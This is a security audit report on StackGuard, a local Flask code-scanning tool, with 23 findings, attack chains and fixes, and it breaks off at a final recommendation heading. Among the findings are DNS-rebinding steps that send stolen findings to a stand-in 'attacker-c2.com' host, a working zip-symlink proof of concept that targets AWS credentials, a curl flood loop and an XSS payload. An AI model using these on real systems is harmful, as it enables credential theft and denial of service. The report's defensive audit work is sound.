# StackGuard — Adversarial Security Audit Report

**Date:** April 28, 2026  
**Auditor:** Senior Security Engineer / Red-Team Specialist  
**Target:** StackGuard v1.1.0 (CLI + Web GUI)  
**Repository:** https://github.com/marez8505/stackguard  
**Scope:** Full application stack — frontend, backend, scanners, reporters, infrastructure  

---

> **Audit Methodology:** This audit was conducted under an adversarial "assume breach" posture. No component was assumed safe. Every data flow was traced from attacker-controlled input to application output. Attack chains were mapped across layers to identify multi-step exploitation paths that would not surface in isolated per-component reviews.

---

## 1. Vulnerability Summary

| ID   | Severity | Title                                               | Component                         |
|------|----------|-----------------------------------------------------|-----------------------------------|
| C-1  | CRITICAL | DNS Rebinding — Full Filesystem Exfiltration        | `app.py`                          |
| C-2  | CRITICAL | Zip Symlink Attack — Arbitrary File Read            | `app.py`, `scanners/code_scanner` |
| H-3  | HIGH     | OSV.dev Leaks Package Names (False "Local Only" UI) | `scanners/dependency_scanner.py`  |
| H-4  | HIGH     | No Rate Limiting — Resource Exhaustion DoS          | `app.py`                          |
| H-5  | HIGH     | Unrestricted Local Filesystem Access                | `app.py`                          |
| H-6  | HIGH     | Scan Session IDOR — No Ownership Binding            | `app.py`                          |
| H-7  | HIGH     | Exception Messages Returned to Client               | `web_utils/scan_runner.py`        |
| M-8  | MEDIUM   | Incomplete CSP — Missing Critical Directives        | `app.py`                          |
| M-9  | MEDIUM   | Latent DOM XSS via Unescaped Class Attribute        | `static/js/sg.js`                 |
| M-10 | MEDIUM   | Unescaped Severity in HTML Reporter Class Attr      | `reporters/html_reporter.py`      |
| M-11 | MEDIUM   | Subprocess with User-Controlled CWD                 | `scanners/config_scanner.py`      |
| M-12 | MEDIUM   | Full File Path Disclosure in API Responses          | `app.py`                          |
| M-13 | MEDIUM   | Memory Exhaustion via Unbounded Session Dict        | `web_utils/scan_runner.py`        |
| M-14 | MEDIUM   | Scan Results Accessible Without Ownership Check     | `app.py`                          |
| L-15 | LOW      | CSRF Token Exposed as Global JS Variable            | `templates/index.html`            |
| L-16 | LOW      | SESSION_COOKIE_SECURE=False                         | `app.py`                          |
| L-17 | LOW      | Ephemeral Secret Key Invalidates CSRF on Restart    | `app.py`                          |
| L-18 | LOW      | No Content-Type Validation on File Upload           | `app.py`                          |
| L-19 | LOW      | ReDoS Potential in Regex Patterns                   | `rules/secrets_patterns.py`       |
| L-20 | LOW      | Temp Dir Path in Downloaded HTML Report             | `reporters/html_reporter.py`      |
| L-21 | LOW      | os.walk Follows Symlinks (Symlink Attack Enabler)   | Multiple scanners                 |
| L-22 | LOW      | No Scan Cancellation Mechanism                      | `web_utils/scan_runner.py`        |
| L-23 | LOW      | OSV.dev API Response Size Uncapped                  | `scanners/dependency_scanner.py`  |

**Total: 23 findings — 2 Critical, 5 High, 7 Medium, 9 Low**

---

## 2. Detailed Findings

---

### C-1 — DNS Rebinding: Full Filesystem Exfiltration

| Field       | Detail                                                |
|-------------|-------------------------------------------------------|
| **Severity**   | CRITICAL                                           |
| **Component**  | `app.py` — all routes                              |
| **CVSS (est)** | 9.3 (AV:N/AC:H/PR:N/UI:R/S:C/C:H/I:H/A:N)        |

**Description**

The Flask application binds to `127.0.0.1:5000` and relies on this as a security boundary. However, it never validates the `Host` header on incoming requests. This enables a DNS rebinding attack: an external attacker controls a domain (`evil.com`) with a short TTL. The victim visits `evil.com`, which initially resolves to the attacker's server. After the victim's browser loads a page with attack JavaScript, the attacker changes the DNS record to point `evil.com` → `127.0.0.1`. The browser's same-origin policy now treats subsequent requests from the attack page to `evil.com:5000` as same-origin — which Flask routes to itself.

**Step-by-Step Exploitation**

```
1. Victim navigates to http://evil.com/attack.html
2. Attacker's page loads. Attacker's JS runs, waits for DNS rebind.
3. evil.com DNS TTL expires → DNS updated to 127.0.0.1
4. JS: fetch('http://evil.com:5000/') → Flask serves index.html
   └─ HTML contains: window.__CSRF = '<valid_token>'
5. JS extracts CSRF token from DOM.
6. JS: POST http://evil.com:5000/api/scan
        { "scan_type": "local", "local_path": "/home/victim" }
        Headers: X-CSRF-Token: <token>
        Cookie: (attacker's domain cookie accepted by Flask)
7. JS: Poll http://evil.com:5000/api/status/<scan_id> until complete.
8. JS: GET http://evil.com:5000/api/results/<scan_id>
   └─ Full findings including secrets, API keys, .env file contents
9. JS: fetch('https://attacker-c2.com/collect', { body: findings })
10. All secrets exfiltrated. Flask's localhost boundary completely bypassed.
```

**Impact**

Full read access to any file readable by the StackGuard process on the victim's machine — including `~/.ssh/id_rsa`, `~/.aws/credentials`, `.env` files, database connection strings, and anything found by the scanners.

**Fix**

Add a `before_request` hook in `app.py`:

```python
ALLOWED_HOSTS = {'127.0.0.1:5000', 'localhost:5000'}

@app.before_request
def validate_host():
    host = request.host  # includes port if non-standard
    if host not in ALLOWED_HOSTS:
        abort(400, description="Invalid Host header.")
```

This is a one-line defence that completely neutralises the DNS rebinding vector.

---

### C-2 — Zip Symlink Attack: Arbitrary File Read

| Field       | Detail                                                      |
|-------------|-------------------------------------------------------------|
| **Severity**   | CRITICAL                                                 |
| **Component**  | `app.py::_safe_extract_zip()`, `scanners/code_scanner.py`|
| **CVSS (est)** | 9.1 (AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:N/A:N)             |

**Description**

`_safe_extract_zip()` performs a zip-slip check using `Path(member).resolve()` to confirm the extracted path stays within `extract_to`. The critical flaw: this check runs **before** the member is extracted. When the member is a symbolic link (e.g., `evil.env` → `/home/user/.aws/credentials`), `Path("extract_to/evil.env").resolve()` resolves to `extract_to/evil.env` (symlink not yet on disk, so OS returns the path as-is). The check passes. The symlink is extracted. Subsequently, `os.walk()` traverses it as a normal file. `_scan_file()` calls `open(filepath)`, which follows the symlink and reads the target.

Supported scan extensions include `.env`, `.yaml`, `.json`, `.py`, `.sh`, `.ini`, `.cfg`, `.toml` — covering virtually every category of sensitive file.

**Exploitation (Proof of Concept)**

```python
import zipfile, os

with zipfile.ZipFile('evil.zip', 'w') as z:
    # Create a symlink entry pointing outside the zip extract dir
    info = zipfile.ZipInfo('evil.env')
    # Set Unix symlink bit in external attributes
    info.create_system = 3          # Unix
    info.external_attr = 0xA1ED0000 # symlink + permissions
    z.writestr(info, '/home/user/.aws/credentials')

# Upload evil.zip to StackGuard → AWS keys appear in scan findings
```

**Impact**

Any file readable by the StackGuard process is exfiltrable. Common targets: `~/.aws/credentials`, `~/.ssh/id_rsa`, `/etc/passwd`, `.env`, database config files. The findings are returned in plaintext via `/api/results`.

**Fix**

After extraction, walk every extracted path and reject symlinks:

```python
import stat

def _safe_extract_zip(zip_path, extract_to):
    with zipfile.ZipFile(zip_path) as zf:
        if len(zf.namelist()) > 20000:
            raise ValueError("Zip contains too many members")
        for member in zf.namelist():
            dest = Path(extract_to) / member
            if not str(dest.resolve()).startswith(str(Path(extract_to).resolve())):
                raise ValueError(f"Zip slip detected: {member}")
            zf.extract(member, extract_to)
    
    # POST-EXTRACTION: reject all symlinks
    for root, dirs, files in os.walk(extract_to):
        for name in files + dirs:
            full = os.path.join(root, name)
            if os.path.islink(full):
                raise ValueError(f"Symlink in zip rejected: {full}")
```

---

### H-3 — OSV.dev Leaks Package Names (False "Local Only" UI Badge)

| Field       | Detail                                           |
|-------------|--------------------------------------------------|
| **Severity**   | HIGH                                          |
| **Component**  | `scanners/dependency_scanner.py`              |

**Description**

The Web GUI displays a prominent badge: **"🔒 Local Only — No Data Leaves This Machine"**. This claim is false when dependency scanning is enabled. `_check_packages_batch()` sends every package name and version from the uploaded project's `requirements.txt`, `package.json`, or `go.mod` to `https://api.osv.dev/v1/querybatch` — a Google-operated public API.

For users scanning internal or proprietary codebases, this leaks:
- Internal library names that reveal the technology stack
- Version numbers that reveal patching cadence
- Package naming conventions that may reveal internal project structure

**Impact**

Misrepresentation of the security posture to users. For corporate/internal codebases scanned via the tool, technology stack is exfiltrated to a third party. Users who accepted the "no data leaves" promise have had that expectation violated.

**Fix**

1. Remove or gate the "Local Only" badge — make it conditional on dependency scanning being disabled.
2. Add an explicit opt-in warning before enabling dep scanning:
   ```
   ⚠️ Dependency scanning sends package names and versions to api.osv.dev (Google).
   Enable only if this is acceptable for your project.
   [Enable Dependency Scanning] [Keep Local-Only Mode]
   ```
3. Long-term: offer an offline OSV data snapshot mode using the [OSV dataset download](https://osv.dev/docs/#section/Data-dumps).

---

### H-4 — No Rate Limiting: Resource Exhaustion DoS

| Field       | Detail                         |
|-------------|--------------------------------|
| **Severity**   | HIGH                        |
| **Component**  | `app.py` — all `/api/*` routes|

**Description**

No rate limiting exists on any endpoint. `/api/scan` starts a new background thread and allocates a `/tmp/stackguard_<uuid>/` directory for each request. An attacker (or a runaway client) can send unlimited concurrent requests.

**Exploitation**

```bash
# Flood scan requests pointing at the root filesystem
while true; do
  curl -s -X POST http://localhost:5000/api/scan \
    -H "Content-Type: application/json" \
    -H "X-CSRF-Token: <token>" \
    -d '{"scan_type":"local","local_path":"/"}' &
done
```

Within seconds: thread pool exhaustion, RAM consumed by `_sessions` dict (each holding full findings), disk filled by temp dirs, server unresponsive.

**Fix**

```python
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

limiter = Limiter(app, key_func=get_remote_address, default_limits=["60 per minute"])

@app.route('/api/scan', methods=['POST'])
@limiter.limit("3 per minute")
def api_start_scan():
    ...
```

Also add a global session cap:

```python
MAX_CONCURRENT_SESSIONS = 10

def create_scan_session():
    if len(_sessions) >= MAX_CONCURRENT_SESSIONS:
        abort(429, "Too many concurrent scans. Please wait.")
```

---

### H-5 — Unrestricted Local Filesystem Access

| Field       | Detail                              |
|-------------|-------------------------------------|
| **Severity**   | HIGH                             |
| **Component**  | `app.py::api_start_scan()`       |

**Description**

When `scan_type = "local"`, the only validation on `local_path` is `path.exists()`. There is no restriction preventing:
- `/etc/` — system configuration
- `/root/` — root home directory
- `/proc/` — kernel process info / memory maps
- `/var/log/` — application logs
- `~/.ssh/` — SSH private keys (expanded by `Path.expanduser()`)
- `~/.aws/credentials` — cloud credentials

`Path(raw).expanduser()` runs before the exists check, meaning `~/../../etc/shadow` is a valid input that expands to an absolute path. Any user with browser access to the tool (or any attacker exploiting C-1) can read arbitrary files.

**Fix**

```python
ALLOWED_BASE_PATHS = [Path.home(), Path('/tmp')]

def _validate_local_path(raw: str) -> Path:
    p = Path(raw).expanduser().resolve()
    if not p.exists():
        raise ValueError("Path does not exist")
    if not any(str(p).startswith(str(base)) for base in ALLOWED_BASE_PATHS):
        raise PermissionError(f"Path outside allowed directories: {p}")
    return p
```

Show a user-visible warning if the path is outside the current working directory.

---

### H-6 — Scan Session IDOR: No Ownership Binding

| Field       | Detail                                                                 |
|-------------|------------------------------------------------------------------------|
| **Severity**   | HIGH                                                                |
| **Component**  | `app.py` — `/api/status/<id>`, `/api/results/<id>`, `/api/report/<id>`, `/api/cleanup/<id>` |

**Description**

Scan IDs are 128-bit UUIDs (unguessable by brute force). However, none of the result endpoints verify that the requesting session owns the scan. Any request with a known `scan_id` receives the full results, regardless of which Flask session initiated the scan. When combined with C-1 (DNS Rebinding), an attacker can create their own scan (obtaining a valid session), then pivot to access any other scan running concurrently.

**Fix**

Bind scan ownership at creation time:

```python
# In create_scan_session():
_sessions[scan_id] = ScanSession(scan_id=scan_id, owner=flask_session.sid)

# In every result endpoint:
@app.route('/api/results/<scan_id>')
def api_results(scan_id):
    session = _get_session(scan_id)
    if session.owner != flask_session.sid:
        abort(403)
    ...
```

---

### H-7 — Exception Messages Returned to Client

| Field       | Detail                                |
|-------------|---------------------------------------|
| **Severity**   | HIGH                               |
| **Component**  | `web_utils/scan_runner.py`         |

**Description**

Unhandled exceptions are caught and their `str(exc)` stored directly in the session error field, then returned via `/api/status`:

```python
except Exception as exc:
    session.error = str(exc)   # UNSAFE
```

This exposes:
- `PermissionError: [Errno 13] Permission denied: '/etc/shadow'` — confirms path exists and is protected
- `FileNotFoundError: /path/to/internal/module.py` — leaks internal project structure
- OS-level error codes, library version strings, internal module names

**Fix**

Map exceptions to generic user-facing messages. Log the full detail server-side only:

```python
import logging
log = logging.getLogger(__name__)

except Exception as exc:
    log.exception("Scan error for session %s", session.scan_id)
    session.error = "Scan failed due to an internal error. Check server logs."
```

---

### M-8 — Incomplete Content Security Policy

| Field       | Detail              |
|-------------|---------------------|
| **Severity**   | MEDIUM           |
| **Component**  | `app.py` — CSP header |

**Description**

The current CSP is missing three directives:

| Missing Directive | Risk Without It |
|-------------------|-----------------|
| `form-action 'self'` | Form submissions can target arbitrary external URLs — enables data exfiltration via form POST if XSS occurs |
| `base-uri 'self'` | A `<base href="https://attacker.com">` tag (from XSS or injected content) redirects all relative URL requests to the attacker |
| `object-src 'none'` | Without this, `default-src` fallback may allow `<object>` / `<embed>` plugin content |

**Fix**

```python
CSP = (
    "default-src 'self'; "
    "script-src 'self'; "
    "style-src 'self'; "
    "img-src 'self' data:; "
    "connect-src 'self'; "
    "font-src 'self'; "
    "form-action 'self'; "       # ADD
    "base-uri 'self'; "          # ADD
    "object-src 'none'; "        # ADD
    "frame-ancestors 'none';"
)
```

---

### M-9 — Latent DOM XSS via Unescaped Class Attribute (sg.js)

| Field       | Detail                       |
|-------------|------------------------------|
| **Severity**   | MEDIUM                    |
| **Component**  | `static/js/sg.js`         |

**Description**

In `renderAttackChains()`, severity values are interpolated directly into an HTML class attribute without escaping:

```javascript
// UNSAFE — ch.severity not escaped
item.innerHTML = `<span class="sev-badge ${ch.severity}">${esc(ch.title)}</span>`;
```

The `esc()` function is correctly applied to text content, but **not** to the class attribute value. If any scanner or future rule produces a severity string containing `"><script>alert(1)</script>`, the XSS executes.

Currently severity values are server-side hardcoded enum strings (`CRITICAL`, `HIGH`, etc.), so this is not immediately exploitable. However:
1. The pattern is fragile — any custom scanner added in the future could break this assumption
2. `renderBreakdowns()` also interpolates `${count}` directly (an integer today, but relies on type safety)

**Fix**

Apply `esc()` to ALL interpolated values in innerHTML template strings, including attribute values:

```javascript
// SAFE
item.innerHTML = `<span class="sev-badge ${esc(ch.severity)}">${esc(ch.title)}</span>`;
```

Alternatively, use DOM API methods for all element construction:

```javascript
const span = document.createElement('span');
span.className = `sev-badge ${ch.severity}`; // Safe — className setter escapes
span.textContent = ch.title;
item.appendChild(span);
```

---

### M-10 — Unescaped Severity in HTML Reporter Class Attribute

| Field       | Detail                          |
|-------------|----------------------------------|
| **Severity**   | MEDIUM                        |
| **Component**  | `reporters/html_reporter.py`   |

**Description**

In `_findings_table()`, the severity value is injected into an HTML class attribute without escaping:

```python
# UNSAFE
f'<span class="sev-badge sev-{sev.lower()}">{sev}</span>'
```

The second `{sev}` uses Python's HTML template, but the class attribute value `sev.lower()` is unescaped. If any finding has a severity string with injected content (from a modified rule or future custom scanner), this produces broken or malicious HTML in the downloaded report.

**Fix**

```python
import html
f'<span class="sev-badge sev-{html.escape(sev.lower())}">{html.escape(sev)}</span>'
```

---

### M-11 — Subprocess with User-Controlled Working Directory

| Field       | Detail                             |
|-------------|-------------------------------------|
| **Severity**   | MEDIUM                           |
| **Component**  | `scanners/config_scanner.py::_is_git_tracked()` |

**Description**

`_is_git_tracked()` calls:

```python
subprocess.run(["git", "ls-files", str(fpath)], cwd=str(fpath.parent), ...)
```

Where `fpath.parent` is derived from the user-uploaded zip contents. The `git ls-files` command is read-only and does not trigger Git hooks under normal circumstances. However:

1. The path has been through symlink extraction (C-2) and may point outside the temp dir
2. Any future developer changing this to `git status`, `git diff`, or `git log` would trigger `.git/hooks/` scripts in the attacker-controlled repository — enabling **remote code execution**
3. Even `git ls-files` can be slow on large repos, enabling DoS

**Fix**

Remove the subprocess entirely. The only use case is checking if a config file is Git-tracked, which can be approximated with a simple heuristic:

```python
def _is_git_tracked(fpath: Path) -> bool:
    """Check if path is within a git repo by looking for .git directory."""
    for parent in fpath.parents:
        if (parent / '.git').exists():
            return True
    return False
```

---

### M-12 — Full File Path Disclosure in API Responses

| Field       | Detail                     |
|-------------|----------------------------|
| **Severity**   | MEDIUM                  |
| **Component**  | `app.py::api_results()`  |

**Description**

Every finding in `/api/results` contains a `file_path` field with the full absolute path on disk:
- For uploads: `/tmp/stackguard_abc123def456/project/src/config.py`
- For local scans: `/home/edward/projects/myapp/database.py`

This reveals:
- The `/tmp` temp directory naming convention (aids exploitation of C-2)
- The user's home directory name and project structure
- Internal file hierarchy

**Fix**

Strip the temp/base directory prefix from all paths before including them in API responses:

```python
def _relativize_path(abs_path: str, base: str) -> str:
    try:
        return str(Path(abs_path).relative_to(base))
    except ValueError:
        return Path(abs_path).name  # fallback to filename only
```

Apply this transformation in `ScanSession.to_dict()` before serialization.

---

### M-13 — Memory Exhaustion via Unbounded Session Dictionary

| Field       | Detail                            |
|-------------|-----------------------------------|
| **Severity**   | MEDIUM                         |
| **Component**  | `web_utils/scan_runner.py`      |

**Description**

`_sessions: Dict[str, ScanSession]` has no size cap. Auto-cleanup runs on a 30-minute TTL, but within that window, an attacker can create thousands of sessions, each holding full scan results (potentially megabytes of findings). At scale, this exhausts RAM and causes the Python process to be OOM-killed.

**Fix**

1. Enforce a global session cap at creation time (see H-4 fix above)
2. Add proactive cleanup when the cap is approached (LRU eviction)
3. Move session storage to disk (`shelve` or SQLite) rather than in-process dict for large result sets

---

### M-14 — Scan Results Accessible Without Session Ownership Check

| Field       | Detail                    |
|-------------|---------------------------|
| **Severity**   | MEDIUM                 |
| **Component**  | `app.py`               |

**Description**

Related to H-6 but distinct: even without the DNS rebinding path, scan results are accessible to any HTTP client that presents a valid `scan_id`. For a tool deployed on a shared machine (multiple local users), this means User A can access User B's scan results if they can observe or guess a scan_id (e.g., from process listing, log file, network capture).

Fix is the same as H-6: bind scan ownership to the creating session.

---

### L-15 — CSRF Token Exposed as Global JavaScript Variable

| Field       | Detail                           |
|-------------|----------------------------------|
| **Severity**   | LOW                           |
| **Component**  | `templates/index.html`         |

**Description**

```html
<script>window.__CSRF = '{{ csrf_token }}';</script>
```

The CSRF token is exposed as a global variable accessible to any JavaScript on the page. A future XSS vulnerability (see M-9) could trivially extract it: `fetch('/api/scan', { headers: { 'X-CSRF-Token': window.__CSRF } })`. This is also one of the inputs used in the DNS rebinding attack chain (C-1).

**Fix**

Store the CSRF token in a `<meta>` tag instead, which is conventionally accessible to application JS but slightly harder to exploit via simple DOM inspection:

```html
<meta name="csrf-token" content="{{ csrf_token }}">
```

In sg.js:
```javascript
const CSRF = document.querySelector('meta[name="csrf-token"]').content;
```

This doesn't eliminate the risk (XSS can still read `<meta>` tags), but it removes the universally-accessible global variable and is the standard practice.

---

### L-16 — SESSION_COOKIE_SECURE=False

| Field       | Detail              |
|-------------|---------------------|
| **Severity**   | LOW              |
| **Component**  | `app.py`         |

**Description**

`SESSION_COOKIE_SECURE` is set to `False`, meaning the session cookie is transmitted over plain HTTP. Acceptable for a localhost-only tool today, but if the app is ever deployed over a network (e.g., on a VM, container, or reverse proxy), session cookies will be sent in plaintext and susceptible to network interception.

**Fix**

Make this conditional:
```python
app.config['SESSION_COOKIE_SECURE'] = not app.debug
```

Or enforce HTTPS-only deployment and set `True` unconditionally for production.

---

### L-17 — Ephemeral Secret Key Invalidates CSRF Tokens on Restart

| Field       | Detail               |
|-------------|----------------------|
| **Severity**   | LOW               |
| **Component**  | `app.py`          |

**Description**

```python
app.secret_key = secrets.token_bytes(32)
```

A new random key is generated on every process start. All Flask sessions (and therefore all CSRF tokens) are invalidated on restart. This is a minor UX issue for a personal tool, but could be confusing — a user who starts a scan, restarts the server, then checks results will get CSRF errors.

**Fix**

Persist the key to a local file on first run:

```python
KEY_FILE = Path.home() / '.stackguard' / 'secret_key'
KEY_FILE.parent.mkdir(exist_ok=True, mode=0o700)
if KEY_FILE.exists():
    app.secret_key = KEY_FILE.read_bytes()
else:
    key = secrets.token_bytes(32)
    KEY_FILE.write_bytes(key)
    KEY_FILE.chmod(0o600)
    app.secret_key = key
```

---

### L-18 — No Content-Type Validation on File Upload

| Field       | Detail                    |
|-------------|---------------------------|
| **Severity**   | LOW                    |
| **Component**  | `app.py` — upload handler|

**Description**

Upload validation relies on filename extension (`.zip`) only. A malicious file with a `.zip` extension but non-zip content will fail at `zipfile.is_zipfile()`, which is fine — but the error path may leak information. No MIME type validation is performed. Polyglot files (valid zip AND another format simultaneously) are accepted.

**Fix**

```python
import magic  # pip install python-magic

def _validate_upload(file) -> None:
    header = file.read(261)
    file.seek(0)
    mime = magic.from_buffer(header, mime=True)
    if mime not in ('application/zip', 'application/x-zip-compressed'):
        abort(400, "Uploaded file must be a ZIP archive")
```

---

### L-19 — ReDoS Potential in Secrets Regex Patterns

| Field       | Detail                          |
|-------------|----------------------------------|
| **Severity**   | LOW                           |
| **Component**  | `rules/secrets_patterns.py`   |

**Description**

Two patterns contain structures vulnerable to catastrophic backtracking on adversarially crafted input:

- `[^'"]{6,}` — repeated character class negation in certain regex engines
- `\s*[=:]\s*['"]([^'"]+)['"]` — nested quantifiers when applied to very long lines without quotes

An attacker could upload a zip containing a file with a crafted long line (e.g., 10,000 characters of `=====`) that causes the regex engine to spend seconds per pattern per line.

**Fix**

Add a line-length cap before regex evaluation:

```python
MAX_LINE_LENGTH = 1000

def _scan_line(line: str, patterns: list) -> list:
    if len(line) > MAX_LINE_LENGTH:
        return []  # Skip pathologically long lines
    return [p for p in patterns if p.search(line)]
```

Consider switching to the `re2` library (linear-time regex) for untrusted input scanning.

---

### L-20 — Temp Directory Path Disclosed in Downloaded Reports

| Field       | Detail                          |
|-------------|----------------------------------|
| **Severity**   | LOW                           |
| **Component**  | `reporters/html_reporter.py`   |

**Description**

The "Scan Target" field in the generated HTML report contains the full path including temp directory: `/tmp/stackguard_abc123/project`. When the user downloads and shares this report (common for security assessments), it reveals internal system structure.

**Fix**

Apply the same path relativization from M-12 fix to the report's scan target field.

---

### L-21 — os.walk Follows Symlinks

| Field       | Detail                   |
|-------------|--------------------------|
| **Severity**   | LOW (enabler for C-2)  |
| **Component**  | Multiple scanners       |

**Description**

`os.walk()` is called without `followlinks=False` (the default is `False` for `os.walk`, but `Path.rglob()` does follow symlinks). In scanner modules that use `Path.rglob('*')`, symlinks are followed by default — this is what enables the C-2 attack to work end-to-end.

**Fix**

Explicitly disable symlink following in all scanner traversal, and/or add a post-extraction symlink check (see C-2 fix).

---

### L-22 — No Scan Cancellation Mechanism

| Field       | Detail                          |
|-------------|----------------------------------|
| **Severity**   | LOW                           |
| **Component**  | `web_utils/scan_runner.py`     |

**Description**

Background scan threads run to completion with no cancellation path. A user who accidentally initiates a scan of `/` or a massive codebase cannot stop it. Combined with H-4, this contributes to resource exhaustion.

**Fix**

Add a cancellation event per session:

```python
session.cancel_event = threading.Event()

# In scanner inner loop:
if session.cancel_event.is_set():
    session.status = 'cancelled'
    return

# New API endpoint:
@app.route('/api/cancel/<scan_id>', methods=['POST'])
def api_cancel(scan_id):
    session = _get_session(scan_id)
    session.cancel_event.set()
    return jsonify({'status': 'cancellation_requested'})
```

---

### L-23 — OSV.dev API Response Size Uncapped

| Field       | Detail                              |
|-------------|--------------------------------------|
| **Severity**   | LOW                               |
| **Component**  | `scanners/dependency_scanner.py`   |

**Description**

`resp.read()` on the OSV.dev API response has no size limit. A malicious or malfunctioning API response of hundreds of megabytes would be read entirely into RAM before JSON parsing fails.

**Fix**

```python
MAX_RESPONSE_BYTES = 10 * 1024 * 1024  # 10 MB

data = resp.read(MAX_RESPONSE_BYTES + 1)
if len(data) > MAX_RESPONSE_BYTES:
    raise ValueError("OSV API response too large")
```

---

## 3. Attack Chains

Attack chains represent multi-step exploitation paths where individual vulnerabilities combine into a more severe outcome.

---

### Chain 1 — Remote Filesystem Exfiltration (CRITICAL)

**Severity:** CRITICAL  
**Prerequisites:** Victim visits a malicious webpage while StackGuard is running  
**Vulnerabilities Chained:** C-1 → L-15 → H-5 → H-6

```
[Attacker]                          [Victim Browser]              [Flask/localhost:5000]
    │                                       │                               │
    │  1. evil.com/attack.html loads        │                               │
    │──────────────────────────────────────>│                               │
    │                                       │  2. DNS rebind: evil.com→127.0.0.1
    │                                       │  3. GET http://evil.com:5000/ │
    │                                       │──────────────────────────────>│
    │                                       │  4. Returns index.html        │
    │                                       │  window.__CSRF = '<token>'    │
    │                                       │<──────────────────────────────│
    │                                       │  5. Extract CSRF from global  │
    │                                       │  6. POST /api/scan            │
    │                                       │  local_path=/home/victim      │
    │                                       │──────────────────────────────>│
    │                                       │  7. scan_id returned          │
    │                                       │<──────────────────────────────│
    │                                       │  8. Poll /api/status          │
    │                                       │  9. GET /api/results          │
    │                                       │<── Full findings (secrets) ───│
    │  10. POST findings to attacker C2     │                               │
    │<──────────────────────────────────────│                               │
```

**Impact:** Complete exfiltration of secrets, API keys, SSH keys from victim's home directory.

---

### Chain 2 — Malicious Zip → AWS Credential Theft (CRITICAL)

**Severity:** CRITICAL  
**Prerequisites:** Attacker can upload a zip to StackGuard (direct access or via chain 1)  
**Vulnerabilities Chained:** C-2 → L-21 → H-7

```
1. Craft zip: evil.env symlink → /home/user/.aws/credentials
2. Upload to /api/scan (scan_type=upload)
3. _safe_extract_zip() runs zip-slip check BEFORE extraction
   └─ Path resolves to extract_to/evil.env (symlink not yet on disk)
   └─ CHECK PASSES
4. Symlink evil.env → ~/.aws/credentials extracted to temp dir
5. os.walk / Path.rglob() traverses it (followlinks=True by default)
6. _scan_file() opens evil.env → reads ~/.aws/credentials
7. Secret patterns match: aws_access_key_id, aws_secret_access_key
8. Credentials appear in /api/results as plaintext findings
```

**Impact:** AWS/cloud credentials exfiltrated. Attacker gains cloud account access.

---

### Chain 3 — Local Access + No Rate Limit → Full DoS (HIGH)

**Severity:** HIGH  
**Prerequisites:** Any HTTP access to StackGuard  
**Vulnerabilities Chained:** H-4 → H-5 → M-13

```
1. Script sends concurrent POSTs to /api/scan, local_path=/
2. Each request:
   - Spawns background thread (thread pool exhaustion)
   - Allocates ScanSession in _sessions dict (memory exhaustion)
   - Creates /tmp/stackguard_<uuid>/ dir (disk exhaustion)
   - Begins os.walk('/') — millions of files
3. After ~30-60 seconds: OOM kill, disk full, or thread starvation
4. Server completely unresponsive
```

---

### Chain 4 — Zip Symlink + Error Leakage → Filesystem Enumeration (HIGH)

**Severity:** HIGH  
**Prerequisites:** Upload capability  
**Vulnerabilities Chained:** C-2 (partial) → H-7

```
1. Upload zip with symlink: probe.py → /etc/shadow
2. Scanner tries to open /etc/shadow
3. PermissionError: [Errno 13] Permission denied: '/etc/shadow'
   └─ Returned via /api/status as session.error
4. Attacker CONFIRMS: /etc/shadow exists and is protected
5. Repeat for arbitrary paths: /root/.ssh/, /etc/passwd, ~/.bashrc
   └─ 404-like error = path doesn't exist
   └─ PermissionError = path exists, protected
   └─ Successful scan = path exists, readable
6. Full filesystem structure mapped without ever directly reading protected files
```

---

### Chain 5 — IDOR + DNS Rebinding → Cross-Session Data Theft (MEDIUM)

**Severity:** MEDIUM  
**Prerequisites:** Two sessions active simultaneously; attacker has chain 1 capability  
**Vulnerabilities Chained:** C-1 → H-6 → M-14

```
1. Attacker uses Chain 1 to create their own scan session
   └─ Obtains scan_id format: 32-char hex UUID
2. User B is running a concurrent scan (scan_id_B known only to User B)
3. If attacker can observe network traffic or log files: obtain scan_id_B
4. GET /api/results/<scan_id_B> with attacker's valid session cookie
   └─ No ownership check → User B's results returned
```

Note: UUID brute force is infeasible (2^128 space). This chain requires an additional information disclosure step (log access, traffic sniffing, or social engineering).

---

## 4. Secure Design Recommendations

These recommendations address systemic design patterns, not individual bugs.

---

### SD-1: Implement Proper Defense in Depth for Localhost Binding

Localhost binding is not a security boundary. The combination of C-1 and C-2 demonstrates that a motivated attacker can bypass it entirely from a remote position. Treat the application as if it were internet-exposed:

- Validate `Host` header (C-1 fix)
- Rate limit all endpoints (H-4 fix)
- Authenticate scan result access (H-6 fix)
- Sanitize all output (H-7 fix)

---

### SD-2: Adopt a "Distrust All Input" Posture for Zip Contents

Zip archives are a well-known attack surface. The current design treats extracted files as trusted after a path check. Correct approach:

1. Reject symlinks immediately after extraction (C-2 fix)
2. Disallow extraction of non-text file types (`.exe`, `.sh`, `.so`)
3. Cap total extracted size (zip bomb protection)
4. Scan extracted content in a separate process with minimal privileges (sandboxing)

---

### SD-3: Principle of Least Privilege for Filesystem Access

The scanner runs with the same privileges as the user. For a tool that scans untrusted code, this is dangerous. Recommended architecture:

```
[Flask Process: network-facing, no filesystem access beyond /tmp]
    │
    │ IPC (Unix socket or subprocess pipe)
    ▼
[Scanner Worker Process: filesystem access, no network access]
    │
    ├─ Runs in a chroot or container
    ├─ No network access (blocks OSV.dev data leakage too)
    └─ Results returned via structured IPC, not shared memory
```

This isolates the attack surface: even if the scanner is compromised, it cannot reach the network. Even if the Flask process is compromised (via DNS rebinding), it cannot directly read filesystem files.

---

### SD-4: Be Honest About Data Flows — Remove the "Local Only" Badge

The "🔒 Local Only" badge is a security misrepresentation. Users making privacy decisions (scanning internal codebases) rely on this claim. Fix: either make it factually correct (implement offline dep scanning), or replace with an accurate description of what does and does not leave the machine.

---

### SD-5: Add Security Regression Tests

None of the critical vulnerabilities (DNS rebinding, zip symlink, path traversal) have corresponding test cases. Recommended additions to a `tests/security/` suite:

```python
def test_host_header_rejection():
    resp = client.get('/', headers={'Host': 'evil.com'})
    assert resp.status_code == 400

def test_zip_symlink_rejected():
    evil_zip = craft_symlink_zip('/etc/passwd')
    resp = client.post('/api/scan', data={'file': evil_zip})
    assert resp.status_code == 400  # not 200

def test_rate_limit_enforced():
    for _ in range(10):
        client.post('/api/scan', json={...})
    resp = client.post('/api/scan', json={...})
    assert resp.status_code == 429

def test_idor_rejected():
    scan_id = create_scan(session_a)
    resp = session_b.get(f'/api/results/{scan_id}')
    assert resp.status_code == 403
```

---

### SD-6: Consider Adding Authentication for Multi-User Environments

